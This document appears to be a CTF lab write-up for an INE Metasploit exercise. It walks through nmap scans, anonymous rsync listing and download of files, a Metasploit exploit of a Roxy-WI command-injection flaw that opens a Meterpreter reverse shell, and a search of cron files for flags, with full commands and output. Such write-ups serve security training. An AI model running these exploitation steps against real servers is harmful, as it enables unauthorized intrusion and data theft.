# Host & Network Penetration Testing: The Metasploit Framework CTF 2

Linux-based systems are frequently targeted in penetration tests due to their prevalence in server environments. This lab focuses on using the Metasploit Framework (MSF) to exploit misconfigured services and vulnerable applications on Linux systems. Participants will leverage MSF to enumerate services, explore file systems, and exploit web applications to achieve shell access.

## Lab Environment

In this lab environment, you will have GUI access to a Kali Linux machine. Two machines are accessible at target1.ine.local and target2.ine.local.

Objective: Using various exploration techniques, complete the following tasks to capture the associated flags:

- Flag 1: Enumerate the open port using Metasploit, and inspect the RSYNC banner closely; it might reveal something interesting.
- Flag 2: The files on the RSYNC server hold valuable information. Explore the contents to find the flag.
- Flag 3: Try exploiting the webapp to gain a shell using Metasploit on target2.ine.local.
- Flag 4: Automated tasks can sometimes leave clues. Investigate scheduled jobs or running processes to uncover the hidden flag.

## Tools

The best tools for this lab are:

- Nmap
- Metasploit Framework
- rsync

## POC

## Solutions

### Flag 1: Enumerate the open port using Metasploit, and inspect the RSYNC banner closely; it might reveal something interesting.

First, as usual we have to perform some nmap scanning to find out what services are running on the machine:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -O -T4 target1.ine.local -oN target1_services.txt
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-17 12:28 IST
Nmap scan report for target1.ine.local (192.192.11.3)
Host is up (0.000044s latency).
Not shown: 999 closed tcp ports (reset)
PORT    STATE SERVICE VERSION
873/tcp open  rsync   (protocol version 31)
MAC Address: 02:42:C0:C0:0B:03 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 1.63 seconds
```

we know that rsync is running on port 873. Now, we utilize rsync to get our first flag:

```sh
┌──(root㉿INE)-[~]
└─# rsync target1.ine.local::
backupwscohen   FLAG1_de747d572c5e4b9fa467e259b9c0371d
```

> [!info]
> rsync is basically a fast and versatile file copying tool.

### Flag 2: The files on the RSYNC server hold valuable information. Explore the contents to find the flag.

the only file we could see from the rsync scan above is `backupwscohen` so we'll try to explore what's in there:

```sh
┌──(root㉿INE)-[~]
└─# rsync target1.ine.local::backupwscohen
drwxr-xr-x          4,096 2026/10/17 12:26:29 .
-rw-r--r--             20 2024/10/28 15:05:40 TPSData.txt
-rw-r--r--             25 2024/10/28 15:05:40 office_staff.vhd
-rw-r--r--             39 2026/10/17 12:26:29 pii_data.xlsx
```

okay it contains some files, now we just have to download the files and see its content:

```sh
┌──(root㉿INE)-[~]
└─# mkdir target1                                                                           

┌──(root㉿INE)-[~]
└─# rsync -av target1.ine.local::backupwscohen ./target1
receiving incremental file list
./
TPSData.txt
office_staff.vhd
pii_data.xlsx

sent 84 bytes  received 341 bytes  283.33 bytes/sec
total size is 84  speedup is 0.20

┌──(root㉿INE)-[~]
└─# cd target1                                                                              

┌──(root㉿INE)-[~/target1]
└─# ls                                                                                      
office_staff.vhd  pii_data.xlsx  TPSData.txt

┌──(root㉿INE)-[~/target1]
└─# cat pii_data.xlsx                                                                       
FLAG2_8533e0aae3bf4e62acce0de545b0da31
```

### Flag 3: Try exploiting the webapp to gain a shell using Metasploit on target2.ine.local.

First, as usual we have to perform nmap scan on target2:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -O -T4 target2.ine.local -oN target2_services.txt
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-17 12:39 IST
Nmap scan report for target2.ine.local (192.192.11.4)
Host is up (0.000039s latency).
Not shown: 998 closed tcp ports (reset)
PORT    STATE SERVICE  VERSION
80/tcp  open  http     Apache httpd 2.4.52 ((Ubuntu))
443/tcp open  ssl/http Apache httpd 2.4.52
MAC Address: 02:42:C0:C0:0B:04 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: Host: roxy-wi.example.com

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.71 seconds
```

if we try to scan for all the available TCP ports, no other services are found but those 2:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -p- target2.ine.local
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-17 12:41 IST
Nmap scan report for target2.ine.local (192.192.11.4)
Host is up (0.000021s latency).
Not shown: 65533 closed tcp ports (reset)
PORT    STATE SERVICE  VERSION
80/tcp  open  http     Apache httpd 2.4.52 ((Ubuntu))
443/tcp open  ssl/http Apache httpd 2.4.52
MAC Address: 02:42:C0:C0:0B:04 (Unknown)
Service Info: Host: roxy-wi.example.com

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 14.55 seconds
```

when we utilize nmap scripting engine:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -p80,443 -sC target2.ine.local                                             
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-17 12:43 IST
Nmap scan report for target2.ine.local (192.192.11.4)
Host is up (0.000037s latency).

PORT    STATE SERVICE  VERSION
80/tcp  open  http     Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Roxy-WI
|_http-server-header: Apache/2.4.52 (Ubuntu)
443/tcp open  ssl/http Apache httpd 2.4.52
| ssl-cert: Subject: commonName=*.roxy-wi.org/organizationName=Roxy-WI/stateOrProvinceName=Almaty/countryName=US
| Not valid before: 2022-07-29T05:20:44
|_Not valid after:  2050-12-14T05:20:44
| tls-alpn: 
|_  http/1.1
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: Roxy-WI
|_ssl-date: TLS randomness does not represent time
MAC Address: 02:42:C0:C0:0B:04 (Unknown)
Service Info: Host: roxy-wi.example.com

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.72 seconds
```

we know that the web app running is utilizing Roxy-WI. now we try to find exploit for that particular web app using msfconsole:

```sh
msf6 > search roxy-wi

Matching Modules
================

   #  Name                             Disclosure Date  Rank       Check  Description
   -  ----                             ---------------  ----       -----  -----------
   0  exploit/linux/http/roxy_wi_exec  2022-07-06       excellent  Yes    Roxy-WI Prior to 6.1.1.0 Unauthenticated Command Injection RCE
   1    \_ target: Unix (In-Memory)    .                .          .      .
   2    \_ target: Linux (Dropper)     .                .          .      .


Interact with a module by name or index. For example info 2, use 2 or use exploit/linux/http/roxy_wi_exec                                                                               
After interacting with a module you can manually set a TARGET with set TARGET 'Linux (Dropper)'                                                                                         

msf6 > use 0
[*] No payload configured, defaulting to cmd/unix/python/meterpreter/reverse_tcp
msf6 exploit(linux/http/roxy_wi_exec) > show options

Module options (exploit/linux/http/roxy_wi_exec):

   Name       Current Setting    Required  Description
   ----       ---------------    --------  -----------
   Proxies                       no        A proxy chain of format type:host:port[,type:ho
                                           st:port][...]
   RHOSTS     target2.ine.local  yes       The target host(s), see https://docs.metasploit
                                           .com/docs/using-metasploit/basics/using-metaspl
                                           oit.html
   RPORT      443                yes       The target port (TCP)
   SSL        true               no        Negotiate SSL/TLS for outgoing connections
   SSLCert                       no        Path to a custom SSL certificate (default is ra
                                           ndomly generated)
   TARGETURI  /                  yes       The URI of the vulnerable instance
   URIPATH                       no        The URI to use for this exploit (default is ran
                                           dom)
   VHOST                         no        HTTP server virtual host


   When CMDSTAGER::FLAVOR is one of auto,tftp,wget,curl,fetch,lwprequest,psh_invokewebrequest,ftp_http:

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SRVHOST  0.0.0.0          yes       The local host or network interface to listen on. T
                                       his must be an address on the local machine or 0.0.
                                       0.0 to listen on all addresses.
   SRVPORT  8080             yes       The local port to listen on.


Payload options (cmd/unix/python/meterpreter/reverse_tcp):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST  127.0.0.1        yes       The listen address (an interface may be specified)
   LPORT  4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Unix (In-Memory)



View the full module info with the info, or info -d command.

msf6 exploit(linux/http/roxy_wi_exec) > set LHOST eth1
LHOST => 192.192.11.2
msf6 exploit(linux/http/roxy_wi_exec) > exploit

[*] Started reverse TCP handler on 192.192.11.2:4444 
[*] Running automatic check ("set AutoCheck false" to disable)
[*] Checking if 192.192.11.4:443 is vulnerable!
[*] 192.192.11.4:443 is vulnerable!
[+] The target is vulnerable. The device responded to exploitation with a 200 OK and test command successfully executed.
[*] Exploiting...
[*] Sending stage (24772 bytes) to 192.192.11.4
[*] Meterpreter session 1 opened (192.192.11.2:4444 -> 192.192.11.4:58764) at 2026-10-17 12:48:12 +0530

meterpreter > shell
Process 362 created.
Channel 1 created.
/bin/bash -i
bash: cannot set terminal process group (359): Inappropriate ioctl for device
bash: no job control in this shell
www-data@target2:/var/www/haproxy-wi$ cd /
cd /
www-data@target2:/$ ls
ls
www-data@target2:/$ bin
boot
dev
etc
flag.txt
home
lib
lib32
lib64
libx32
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var


www-data@target2:/$ cat flag.txt
cat flag.txt
www-data@target2:/$ FLAG3_5516aed3d2b44945aab9d295d14013bf
```

### Flag 4: Automated tasks can sometimes leave clues. Investigate scheduled jobs or running processes to uncover the hidden flag.

so basically what i do is i just search for the string "flag" in `/etc`:

```sh
meterpreter > shell
Process 384 created.
Channel 4 created.
/bin/bash -i
bash: cannot set terminal process group (359): Inappropriate ioctl for device
bash: no job control in this shell
www-data@target2:/etc$ grep -ri "flag"
grep -ri "flag"
grep: shadow: Permission denied
grep: .pwd.lock: Permission denied
grep: security/opasswd: Permission denied
grep: gshadow: Permission denied
grep: sudoers.d/README: Permission denied
grep: sudoers: Permission denied
grep: mysql/debian.cnf: Permission denied
grep: shadow-: Permission denied
grep: ssl/private: Permission denied
grep: gshadow-: Permission denied
www-data@target2:/etc$ pam.conf:# name  type       flag                                         #
default/useradd:# This argument is used when the -n flag is specified.
netconfig:#       <network_id> <semantics> <flags> <protofamily> <protoname> \
security/namespace.init:# a flag whether the instance dir was newly created (0 - no, 1 - yes) in $3,
cron.d/www-data-cron:* * * * * www-data echo "FLAG4_771cb217892b4c2197e961b54e176864"
sudo_logsrvd.conf:# flag.  If no port is specified, port 30343 will be used for plaintext
matplotlibrc:## FreeType hinting flag ("foo" corresponds to FT_LOAD_FOO); may be one of the
fonts/conf.avail/90-synthetic.conf:               set the embolden flag
```